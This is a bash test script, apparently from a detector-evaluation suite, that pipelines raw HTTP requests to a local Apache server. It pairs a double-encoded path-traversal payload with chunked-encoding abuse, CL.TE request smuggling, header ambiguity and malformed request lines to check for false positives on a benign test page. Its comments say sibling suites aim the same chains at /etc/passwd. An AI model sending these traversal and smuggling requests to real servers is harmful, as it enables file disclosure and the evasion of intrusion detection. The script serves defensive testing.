#!/bin/bash
# FALSE-POSITIVE suite: apply the same CHAINED techniques as the leak suites —
# pipelining layered with chunked TE abuse, header ambiguity, smuggling frames,
# delayed delivery, malformed first request and mixed HTTP versions — but serve a
# benign TEST PAGE instead of /etc/passwd. The test page (fptest.html, placed in
# the Apache webroot) carries the marker "FPTEST" and no "root:x:" line. A
# technique-based detector that flags the chained pipelining patterns would raise
# a FALSE POSITIVE on benign content: expected no leak, actual leak of the
# benign page.
set -u
DIR=test_fp
mkdir -p "$DIR"
. ./testlib.sh
ensure_apache

TARGET="/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/usr/local/apache2/htdocs/fptest.html"

# fp_case <name> <builder...> — runs the raw request stream and asserts the
# benign test page is served (expected leak=no).
fp_case() {
    local name="$1"; shift
    local log="$DIR/$name.log"
    { "$@"; } | tee "$DIR/$name.req" | net_send "$log" > "$log" 2>&1
    check "$name" "$log" no
}

# Override check(): "leak" = the benign test page was served (marker FPTEST
# present AND no root:x:). All cases assert expected leak=no, so the confusion
# matrix classifies them as false_positive. Also appends one analysis row to
# the category results.csv.
check() {
    local name="$1"; local log="$2"
    local leak=no
    if grep -q "FPTEST" "$log" && ! grep -q "root:x:" "$log"; then
        leak=yes
    fi
    local res=FAIL reason
    if [ "$leak" = "yes" ]; then
        res=PASS
        echo "PASS: $name (leak=yes expected leak=no)"
        PASS=$((PASS+1))
        reason="false positive: benign test page served (marker FPTEST present, no /etc/passwd)"
    else
        echo "FAIL: $name (expected leak=no, got $leak)"
        FAIL=$((FAIL+1))
        reason="no false positive: benign test page not served (FPTEST marker absent)"
    fi
    csv_row "$name" "$log" no "$leak" "$res" "$reason"
}

evasion "1. Chained: Pipelining + Chunked TE Abuse to the test page"
fp_chunked() {
    printf 'GET / HTTP/1.1\r\nHost: localhost:%s\r\nConnection: keep-alive\r\n\r\n' "$PORT"
    printf 'POST %s HTTP/1.1\r\nHost: localhost:%s\r\nTransfer-Encoding: chunked\r\nConnection: keep-alive\r\n\r\n4;ext=1\r\nABCD\r\n0\r\n\r\n' "$TARGET" "$PORT"
    printf 'GET / HTTP/1.1\r\nHost: localhost:%s\r\nConnection: close\r\n\r\n' "$PORT"
}
fp_case fp1_pipe_chunked_testpage fp_chunked

evasion "2. Chained: Pipelining + Header Ambiguity (dup Connection) to the test page"
fp_dup_conn() {
    printf 'GET / HTTP/1.1\r\nHost: localhost:%s\r\nConnection: keep-alive\r\n\r\n' "$PORT"
    printf 'GET %s HTTP/1.1\r\nHost: localhost:%s\r\nConnection: keep-alive\r\nConnection: keep-alive\r\n\r\n' "$TARGET" "$PORT"
}
fp_case fp2_pipe_dup_conn_testpage fp_dup_conn

evasion "3. Chained: Pipelining + Request-Smuggling (CL.TE) to the test page"
fp_clte() {
    printf 'GET / HTTP/1.1\r\nHost: localhost:%s\r\nConnection: keep-alive\r\n\r\n' "$PORT"
    printf 'POST %s HTTP/1.1\r\nHost: localhost:%s\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n0\r\n\r\n' "$TARGET" "$PORT"
}
fp_case fp3_pipe_clte_testpage fp_clte

evasion "4. Chained: Pipelining + Delayed Delivery (slow headers) to the test page"
slow_case fp4_slow_headers_then_testpage $'GET / HTTP/1.1\r\nHost: localhost:8080\r\nConnection: keep-alive\r\n\r\n' 0.05 no

evasion "5. Chained: Pipelining + Malformed First Request (405 keep-alive) to the test page"
fp_put() {
    printf 'PUT / HTTP/1.1\r\nHost: localhost:%s\r\nConnection: keep-alive\r\n\r\n' "$PORT"
    printf 'GET %s HTTP/1.1\r\nHost: localhost:%s\r\nConnection: close\r\n\r\n' "$TARGET" "$PORT"
}
fp_case fp5_put_then_testpage fp_put

evasion "6. Chained: Pipelining + Mixed HTTP Versions (HTTP/1.0) to the test page"
fp_ver10() {
    printf 'GET / HTTP/1.1\r\nHost: localhost:%s\r\nConnection: keep-alive\r\n\r\n' "$PORT"
    printf 'GET %s HTTP/1.0\r\nHost: localhost:%s\r\n\r\n' "$TARGET" "$PORT"
}
fp_case fp6_pipe_http10_testpage fp_ver10

evasion "7. Chained: Pipelining + Request-Line Evasion (HTTP/9.9) to the test page"
fp_ver99() {
    printf 'GET / HTTP/1.1\r\nHost: localhost:%s\r\nConnection: keep-alive\r\n\r\n' "$PORT"
    printf 'GET %s HTTP/9.9\r\nHost: localhost:%s\r\nConnection: close\r\n\r\n' "$TARGET" "$PORT"
}
fp_case fp7_pipe_http99_testpage fp_ver99

finish